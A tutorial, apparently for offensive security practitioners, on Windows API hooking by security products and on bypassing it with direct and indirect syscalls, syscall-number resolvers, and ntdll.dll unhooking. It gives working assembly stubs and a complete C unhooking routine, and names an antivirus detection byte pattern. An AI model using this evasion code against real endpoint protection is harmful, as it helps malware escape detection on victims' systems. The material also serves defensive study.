# API hooking

## IAT Hooking

Developers typically access API functionality through the relevant SDK header files.  For example, to pop a message box, you'd include _windows.h_ and call the desired MessageBox function.

```c
#include <windows.h>

int main() {
    return MessageBoxW(NULL, L"Hello World", L"Example", 0);
}
```

When this gets compiled into a PE, a data directory called the "Import Directory" is created, which can be viewed with tools like [PE-bear](https://github.com/hasherezade/pe-bear) and [CFF Explorer](https://ntcore.com/explorer-suite/).

![image](image removed)

Because MessageBoxW is implemented in User32.dll, a corresponding entry gets added to the PE's import directory.  When the PE is executed, the Windows loader loops through each DLL entry and ensures that each one is loaded into the process.  It also loops through every function that is used in each loaded DLL, resolves the memory address of where each function is in memory and patches the real address back into the import directory.

In simple terms, this is just GetModuleHandle or LoadLibrary to get the base address of each DLL, and then GetProcAddress for each function.  The result of GetProcAddress is patched into the Import Address Table (IAT) to provide a simple in-memory look-up table of function names and pointers.

When the PE itself is running and wants to call one of these functions, MessageBoxW in this example, it simply grabs the memory address from the IAT and executes the corresponding function pointer.  We can show this in WinDbg.  When launching an executable, it will automatically break after the loader has dealt with the IAT.  The `lm` (list modules) command shows all the modules that have been loaded and at which memory addresses.

![image](image removed)

This shows that User32.dll has been loaded starting at memory address **00007ffd`c3510000** and ending at **00007ffd`c36da000**.

This tells us that the loaded size of the DLL is 1,875,968 bytes (or 1CA000 in hex), which is confirmed by loading User32.dll into PE-bear.

![image](image removed)

The `x` (examine symbols) command shows that the MessageBoxW function is at the address **00007ffd`c3532e70**.

```
0:000> x User32!MessageBoxW
00007ffd`c3532e70 USER32!MessageBoxW (MessageBoxW)
```

However, if we disassemble our program's main function, we see a jmp instruction where the target address is being read from **00007ff6`f3daf260**, so what is this?

![image](image removed)

This holds the resolved MessageBoxW function pointer in the IAT.  We can demonstrate this by first dumping the PE headers of our program's image using the `!dh` command.  The output is fairly long, but it shows the image base address, as well as the offset and size of the IAT directory.

```
0:000> !dh ExampleApp

[...snip...]

00007ff6f3da0000 image base

[...snip...]

F000 [     270] address [size] of Import Address Table Directory
```

F000 is the offset of the IAT from the image base and 270 is the size of the IAT.  We can therefore calculate that the IAT begins at **00007ff6`f3daf000** and ends at **00007ff6`f3daf270**.  The `dps` (display words and symbols) command will display this memory range as series of addresses and symbols.

The output shows that **00007ff6`f3daf260** is pointing to another memory address, **00007ffd`c3532e70**, which is the MessageBoxW function in User32.dll.

```
0:000> dps 00007ff6`f3daf000 00007ff6`f3daf270

[...snip...]

00007ff6`f3daf260  00007ffd`c3532e70 USER32!MessageBoxW
```

IAT hooking is when a 3rd party module overwrites these resolved function pointers after they've been populated by the Windows loader.  This is done so that the addresses point to functions within a security products own DLL, rather than the original DLL.  When an application tries to call an imported function, like MessageBoxW, execution is sent to a "detour" function controlled by the 3rd party DLL.  From there, the DLL can do whatever it likes.  It can inspect and log the parameters being passed, it can forward the call on to the legitimate function (the hooking logic typically backs up the original function pointers before overwriting them).  It can even modify the function parameters, or block execution entirely.

## Inline Hooking

Inline hooking is a technique where the executable code of a target function is overwritten in memory to hijack execution flow.  The hook replaces the first few instructions of the target function with an unconditional jump to a detour function.  A "trampoline" function is also created, which preserves the overwritten instructions and provides an unconditional branch to the remainder of the target function.  When execution reaches the target function, control jumps directly back to the detour function.

The following diagram illustrates this concept.

![image](image removed)

Prior to any hooking taking place, the first few instructions for MessageBoxW looks like this:

```
0:000> u User32!MessageBoxW
sub     rsp,38h
xor     r11d,r11d
cmp     dword ptr [USER32!gfEMIEnable (00007ffd`c35e5848)],r11d
je      USER32!MessageBoxW+0x35 (00007ffd`c3532ea5)
mov     rax,qword ptr gs:[30h]
mov     r10,qword ptr [rax+48h]
xor     eax,eax
```

> [!INFO] Info
> Memory addresses have been removed for brevity.

After the function has been hooked, the instructions have been overwritten with the following:

```
0:000> u User32!MessageBoxW
jmp     00007ffd`83520178
int     3
int     3
```

If we disassemble the instructions at this address, we see another jmp.  But this time, the address is being read from **00007ffd`83520170**.

```
0:000> u 00007ffd`83520178
jmp     qword ptr [00007ffd`83520170]
```

By reading the address stored in **00007ffd`83520170**, we see that it's pointing to the detour function.

```
0:000> dps 00007ffd`83520170
00007ff7`ab021080 HOOK64!MessageBoxW_Detour
```

Disassembling the detour function shows that it's also reading an address to jump to.  This time from **00007ff7`ab028788**, which the trampoline.

```
0:000> u 00007ff7`ab021080
lea     rdx,[HOOK64!`string' (00007ff7`ab026488)]
jmp     qword ptr [HOOK64!MessageBoxW_Trampoline (00007ff7`ab028788)]
```

> [!INFO] Info
> The string for which the address is being loaded is "This function has been hooked!".  The trampoline will eventually call the real MessageBoxW function with this tampered parameter.

In this examples, reading the address stored in **00007ff7`ab028788** gives **00007ffd`83520120**.

```
0:000> dps 00007ff7`ab028788
00007ff7`ab028788  00007ffd`83520120
```

Disassembling the instructions at this address show the first couple of instructions from the original MessageBoxW function: `sub rsp, 38h`, `xor r11d, r11d`.  This is consistent with the statement above that the trampoline "preserves the overwritten instructions".  These are followed by yet another jump instruction: `` jmp qword ptr [00007ffd`83520168] ``.

```
0:000> u 00007ffd`83520120
sub     rsp,38h
xor     r11d,r11d
jmp     qword ptr [00007ffd`83520168]
int     3
int     3
```

The address stored in **00007ffd`83520168** is back inside the hooked MessageBoxW function at a slight offset, **+0x7** in this case.

```
0:000> dps 00007ffd`83520168
00007ffd`83520168  00007ffd`c3532e77 USER32!MessageBoxW+0x7
```

The instructions at **00007ffd`c3532e77** are a continuation of the real function's code, beyond where the hook was installed.

```
0:000> u 00007ffd`c3532e77
cmp     dword ptr [USER32!gfEMIEnable (00007ffd`c35e5848)],r11d
je      USER32!MessageBoxW+0x35 (00007ffd`c3532ea5)
mov     rax,qword ptr gs:[30h]
mov     r10,qword ptr [rax+48h]
xor     eax,eax
```

This was a brief overview of just one type of inline hooking.  Since instructions are being overwritten in memory, the module doing the hooking is free to implement that logic in lots of different ways.  The most obvious form of hooking include jmp or call instructions to hardcoded addresses, or addresses being read from other addresses.

## Manual syscalls

One of the most popular techniques for bypassing user land API hooks is to execute a system call without explicitly going via a user mode API.  This works because executing a `syscall` instruction transitions code execution into the kernel without going through any user mode hooks that might be in place.

There are two flavours of making syscalls - known as "direct" and "indirect".

### Direct syscalls

A 'direct' syscall is where you write an assembly stub that executes a syscall instruction in a similar way that the genuine stubs in ntdll.dll do.  That is to say, move a syscall number (SSN) into the EAX register and then execute a syscall instruction.

Visual Studio supports the Microsoft Macro Assembler (MASM), which can seamlessly compile raw assembly into programs written in C(++).  Here's some example code:

```
.code

	NtOpenProcess proc
		mov r10, rcx
		mov eax, 26h
		syscall
		ret
	NtOpenProcess endp

	NtClose proc
		mov r10, rcx
		mov eax, 0Fh
		syscall
		ret
	NtClose endp

end
```

syscalls.asm

```c
#pragma once

#include <Windows.h>

#define NT_SUCCESS(Status) (((NTSTATUS)(Status)) >= 0)

typedef struct _UNICODE_STRING {
	USHORT Length;
	USHORT MaximumLength;
	PWSTR  Buffer;
} UNICODE_STRING, * PUNICODE_STRING;

typedef struct _OBJECT_ATTRIBUTES {
	ULONG Length;
	HANDLE RootDirectory;
	PUNICODE_STRING ObjectName;
	ULONG Attributes;
	PVOID SecurityDescriptor;
	PVOID SecurityQualityOfService;
} OBJECT_ATTRIBUTES, * POBJECT_ATTRIBUTES;

#define InitializeObjectAttributes(p, n, a, r, s) { \
    (p)->Length = sizeof(OBJECT_ATTRIBUTES); \
    (p)->RootDirectory = r; \
    (p)->Attributes = a; \
    (p)->ObjectName = n; \
    (p)->SecurityDescriptor = s; \
    (p)->SecurityQualityOfService = NULL; \
    }

typedef struct _CLIENT_ID {
	HANDLE UniqueProcess;
	HANDLE UniqueThread;
} CLIENT_ID, * PCLIENT_ID;

EXTERN_C_START

NTSTATUS
NTAPI
NtOpenProcess(
	_Out_    PHANDLE            ProcessHandle,
	_In_     ACCESS_MASK        DesiredAccess,
	_In_     POBJECT_ATTRIBUTES ObjectAttributes,
	_In_opt_ PCLIENT_ID         ClientId
);

NTSTATUS
NTAPI
NtClose(
	_In_ HANDLE Handle
);

EXTERN_C_END
```

syscalls.h

```cpp
#include "syscalls.h"
#include <cwchar>

void DebugPrintf(const wchar_t* fmt, ...) {
    wchar_t buffer[512];
    va_list args;
    va_start(args, fmt);
    vswprintf(buffer, sizeof(buffer) / sizeof(wchar_t), fmt, args);
    va_end(args);

    OutputDebugStringW(buffer);
}

int main()
{
    NTSTATUS          status;
    HANDLE            hProcess = NULL;
    OBJECT_ATTRIBUTES objAttr;
    CLIENT_ID         cid;

    InitializeObjectAttributes(&objAttr, NULL, 0, NULL, NULL);

    cid.UniqueProcess = (HANDLE)39692;
    cid.UniqueThread = (HANDLE)0;

    DebugPrintf(L"Calling NtOpenProcess... ");

    status = NtOpenProcess(
        &hProcess,
        PROCESS_ALL_ACCESS,
        &objAttr,
        &cid);

    DebugPrintf(L"%lp\n", hProcess);

    if (NT_SUCCESS(status))
    {
        NtClose(hProcess);
        DebugPrintf(L"%Exiting main...\n");
        return 0;
    }

    return 1;
}
```

main.cpp

If we build and load this program into WinDbg and put a break point on _ntdll!NtOpenProcess,_ we see that it never gets hit.  This is because we're executing the syscall instruction directly, not the NtOpenProcess function exported from ntdll.dll.

```
0:000> bp ntdll!NtOpenProcess
0:000> g
Calling NtOpenProcess... 00000000000000C4
Exiting main...
```

One drawback to direct syscalls is the call stack that it produces.  Under normal circumstances, a call to OpenProcess would look something like:

```
ntdll!NtOpenProcess
KERNELBASE!OpenProcess+0x56
Demo!main+0xa0
```

But by making a direct syscall, the call stack looks more like:

```
SyscallDemo!NtOpenProcess
SyscallDemo!main+0xb7
```

It's anomalous for syscalls to be made without going through ntdll.dll, so anything looking at these calls stacks will be able to spot very quickly that a direct syscall is being executed.  Some anti-virus products may also flag programs that contain byte patterns of `0xB8, 0x??, 0x00, 0x00, 0x00, 0x0F, 0x05`, which is the direct syscall stub.

```
b8 ?? 00 00 00    mov    eax,0x??
0f 05             syscall
```

### Indirect syscalls

The call stack issue can be somewhat mitigated by using 'indirect' syscalls.  This is a slightly different technique where we execute a jmp to a memory location that contains a syscall instruction, rather than executing the syscall instruction 'directly'.

Let's go back and have a look at what NtOpenProcess looks like in WinDbg.

```
0:000> uf ntdll!NtOpenProcess
00007ffd`2a6e1fb0 4c8bd1           mov     r10,rcx
00007ffd`2a6e1fb3 b826000000       mov     eax,26h
00007ffd`2a6e1fb8 f604250803fe7f01 test    byte ptr [SharedUserData+0x308 (00000000`7ffe0308)],1
00007ffd`2a6e1fc0 7503             jne     ntdll!NtOpenProcess+0x15 (00007ffd`2a6e1fc5)  Branch
00007ffd`2a6e1fc2 0f05             syscall
00007ffd`2a6e1fc4 c3               ret
```

In this instance, the syscall instruction (line 6) is at **00007ffd`2a6e1fc2**.  If we move the SSN into EAX as usual and then jump to this address, the syscall instruction will still execute, but the call stack shows it coming from _ntdll!NtOpenProcess_ rather than our own module.

Here's a small code snippet:

```
EXTERN ntOpenProcessSyscall:QWORD

.code

	NtOpenProcess proc
		mov r10, rcx
		mov eax, 26h
		jmp QWORD PTR [ntOpenProcessSyscall]
	NtOpenProcess endp

end
```

syscalls.asm

```c
EXTERN_C_START

UINT_PTR ntOpenProcessSyscall = 140725315313602;

...

EXTERN_C_END
```

syscalls.h

And the resulting call stack:

```
ntdll!NtOpenProcess+0x12
SyscallDemo!main+0x134
```

You can actually fool some products by jumping to the syscall instruction of a completely different Nt* function.  For example, using the SSN for NtOpenProcess but jumping to the syscall instruction inside NtClose.

```
EXTERN ntCloseSyscall:QWORD

.code

	NtOpenProcess proc
		mov r10, rcx
		mov eax, 26h					; <- ssn of NtOpenProcess
		jmp QWORD PTR [ntCloseSyscall]  ; <- jmp to syscall in NtClose
	NtOpenProcess endp

end
```

```
ntdll!NtClose+0x12
SyscallDemo!main+0xb7
```

This still works fine because it's the SSN contained in EAX that determines how the call is routed in the kernel.

### Syscall libraries

You may have noticed that  the examples above use hardcoded values such as the SSNs and memory addresses.  However, this isn't feasible in the real world for two main reasons:

- SSNs vary between different versions of Windows.
- [ASLR](https://en.wikipedia.org/wiki/Address_space_layout_randomization) ensures that DLLs are not loaded into the same memory addresses between reboots.

We want our offensive tools to be as portable as possible and work on a wide variety of targets.  For that reason, multiple projects exist that can dynamically resolve SSN and function addresses at runtime.

Looking back at NtOpenProcess,  you'd be forgiven for thinking you could do something like resolve its function pointer, add 4 to get the SSN and 18 to get the jmp location...

```
0:000> uf ntdll!NtOpenProcess
00007ffd`2a6e1fb0 4c8bd1           mov     r10,rcx
00007ffd`2a6e1fb3 b826000000       mov     eax,26h
00007ffd`2a6e1fb8 f604250803fe7f01 test    byte ptr [SharedUserData+0x308 (00000000`7ffe0308)],1
00007ffd`2a6e1fc0 7503             jne     ntdll!NtOpenProcess+0x15 (00007ffd`2a6e1fc5)  Branch
00007ffd`2a6e1fc2 0f05             syscall
00007ffd`2a6e1fc4 c3               ret
```

Code to achieve that could look something like this:

```c
HMODULE hModule = GetModuleHandle(L"ntdll.dll");
UINT_PTR pNtOpenProcess = (UINT_PTR)GetProcAddress(hModule, "NtOpenProcess");

/* the SSN is at +4 */
WORD ssn = *(PWORD)(pNtOpenProcess + 4);
DebugPrintf(L"SSN is %d\n", ssn);

/* the syscall instruction is at +18 */
UINT_PTR pSyscall = pNtOpenProcess + 0x12;
DebugPrintf(L"JMP instruction @ %lp\n", pSyscall);
```

```
0:000> g
SSN is 38
JMP instruction @ 00007FFAC79E1FC2
```

However, this isn't reliable in the real world because inline hooks typically overwrite these instructions.  We therefore can't assume these exact offsets will give us the correct data.

#### Hell's Gate

One of the first public projects to tackle this issue was [Hell's Gate](https://github.com/am0nsec/HellsGate).  This is a direct syscall library, so it resolves only SSNs at runtime.  After resolving a target function (which it actually does by walking ntdll's Export Address Table (EAT)), it then walks the function instructions and looks for the `b8` (mov) opcode.  If the opcode is found then the next WORD (2 bytes) are assumed to be the SSN.

#### Halo's Gate

[Halo's Gate](https://blog.sektor7.net/#!res/2021/halosgate.md) is an updated version of Hell's Gate, designed to overcome its one main weakness.  If Hell's Gate is unable to locate a suitable mov instruction in a hooked function, then it would be unable to provide an SSN.  Halo's Gate works on the premise that not every Nt* function is likely to be hooked.

For example, if NtOpenProcess is hooked and its SSN cannot be located, Halo's Gate will start looking at its neighbouring functions, NtQueryInformationThread and NtSetInformationFile.  On Windows 11, these have SSNs of  0x25 and 0x27 respectively, so if those are not hooked, then it's easy to deduce that NtOpenProcess has an SSN of 0x26.  If its immediate neighbours are hooked, it just keeps searching outward until it finds one that isn't, and adjusts its SSN by the number of neighbours it had to visit.

#### Tartarus' Gate

Tartarus' Gate is yet another evolution on top of Halo's Gate, and enhances the way hooked functions are identified.  Halo's Gate checks for a hook by looking at the first 3 bytes to see if it matches the sequence `4c 8b d1` (mov r10, rcx).  This is under the assumption that an inline hook is placed directly at the start of a function.  However, this isn't always the case, as some vendors preserve these instructions and overwrite the mov eax instruction instead.

Tartarus' Gate takes this into consideration by performing an additional check to see if the 4th byte is an `e9` (jmp) opcode.

## API unhooking

API 'unhooking' is a technique where the hooks put in place by a product are overwritten.  This could mean restoring the original function pointers in the case of IAT hooking, or restoring the original function instructions in the case of inline hooking.  Since inline hooking is more common than IAT hooking, let's look at an example of how to do that.

As multiple functions in ntdll could be hooked, it's actually easier to just completely replace the entire executable code in memory, rather than tackling functions individually.  The high level steps are to:

- Read a clean version of ntdll.dll from disk.
- Get the base address of the hooked ntdll.dll in memory.
- Locate its .text section.
- Make the .text region writable.
- Copy the .text section from the clean version over the hooked version.
- Restore the .text section's memory permissions.
- Flush the instruction cache.
- Close handles.

The following is an example of how to unhook ntdll.dll.

```c
void UnhookNtdll()
{
    /* load a clean copy of ntdll into memory */
    HANDLE hFile = CreateFile(
        L"C:\\Windows\\System32\\ntdll.dll",
        GENERIC_READ,
        FILE_SHARE_READ,
        NULL,
        OPEN_EXISTING,
        0,
        NULL
    );

    HANDLE hMapping = CreateFileMapping(
        hFile,
        NULL,
        PAGE_READONLY | SEC_IMAGE,
        0,
        0,
        NULL
    );

    LPVOID hFileView = MapViewOfFile(
        hMapping,
        FILE_MAP_READ,
        0,
        0,
        0
    );

    printf("Fresh ntdll.dll mapped to %p\n", hFileView);

    /* get ntdll's base address */
    LPVOID hModule = (LPVOID)GetModuleHandle(L"ntdll.dll");
    printf("Hooked ntdll.dll @ %p\n", hModule);

    /* parse DLL headers */
    PIMAGE_DOS_HEADER dosHeader = (PIMAGE_DOS_HEADER)hModule;
    PIMAGE_NT_HEADERS ntHeader = (PIMAGE_NT_HEADERS)((ULONG_PTR)hModule + dosHeader->e_lfanew);

    /* loop over each section */
    for (int i = 0; i < ntHeader->FileHeader.NumberOfSections; i++)
    {
        PIMAGE_SECTION_HEADER sectionHeader = (PIMAGE_SECTION_HEADER)((ULONG_PTR)IMAGE_FIRST_SECTION(ntHeader) + ((ULONG_PTR)IMAGE_SIZEOF_SECTION_HEADER * i));

        /* is this the .text section? */
        if (!strcmp((char*)sectionHeader->Name, (char*)".text"))
        {
            LPVOID lpSection = (LPVOID)((ULONG_PTR)hModule + (ULONG_PTR)sectionHeader->VirtualAddress);
            printf("ntdll.dll .text section @ %p\n", lpSection);

            /* make the section writeable */
            DWORD oldProtection = 0;
            VirtualProtect(
                lpSection,
                sectionHeader->Misc.VirtualSize,
                PAGE_EXECUTE_READWRITE,
                &oldProtection
            );

            printf("Changed section from %d to 64\n", oldProtection);

            /* copy clean section over the hooked one */
            memcpy(
                lpSection,
                (LPVOID)((ULONG_PTR)hFileView + (ULONG_PTR)sectionHeader->VirtualAddress),
                sectionHeader->Misc.VirtualSize
            );

            printf("Copied %d bytes\n", sectionHeader->Misc.VirtualSize);

            /* restore memory permissions */
            VirtualProtect(
                lpSection,
                sectionHeader->Misc.VirtualSize,
                oldProtection,
                &oldProtection
            );

            printf("Restored section to %d\n", oldProtection);

            /* in case the previous instructions were cached */
            FlushInstructionCache(
                (HANDLE)-1,
                lpSection,
                sectionHeader->Misc.VirtualSize
            );

            break;
        }
    }

    /* cleanup */
    UnmapViewOfFile(hFileView);
    CloseHandle(hMapping);
    CloseHandle(hFile);
}
```

Before the unhooking code runs, we see that NtOpenProcess is hooked with a jmp instruction.

```
0:000> u ntdll!NtOpenProcess
ntdll!NtOpenProcess:
00007ffa`c79e1fb0 e9c3e1febf      jmp     00007ffa`879d0178
00007ffa`c79e1fb5 cc              int     3
00007ffa`c79e1fb6 cc              int     3
00007ffa`c79e1fb7 cc              int     3
```

Afterwards, the original code has been restored.

```
Fresh ntdll.dll mapped to 000002D22DBB0000
Hooked ntdll.dll @ 00007FFAC7880000
ntdll.dll .text section @ 00007FFAC7881000
Changed section from 32 to 64
Copied 1486332 bytes
Restored section to 64
```

```
0:000> u ntdll!NtOpenProcess
ntdll!NtOpenProcess:
00007ffa`c79e1fb0 4c8bd1           mov     r10,rcx
00007ffa`c79e1fb3 b826000000       mov     eax,26h
00007ffa`c79e1fb8 f604250803fe7f01 test    byte ptr [SharedUserData+0x308 (00000000`7ffe0308)],1
00007ffa`c79e1fc0 7503             jne     ntdll!NtOpenProcess+0x15 (00007ffa`c79e1fc5)
00007ffa`c79e1fc2 0f05             syscall
00007ffa`c79e1fc4 c3               ret
```

A potential downside to this technique is by using user mode APIs like CreateFile, MapViewOfFile, and VirtualProtect.  Since these may be hooked themselves, a product could spot that we're reading ntdll.dll from disk to perform the unhooking.  Some products may also periodically verify the integrity of its hooks and re-hook and/or alert as necessary.
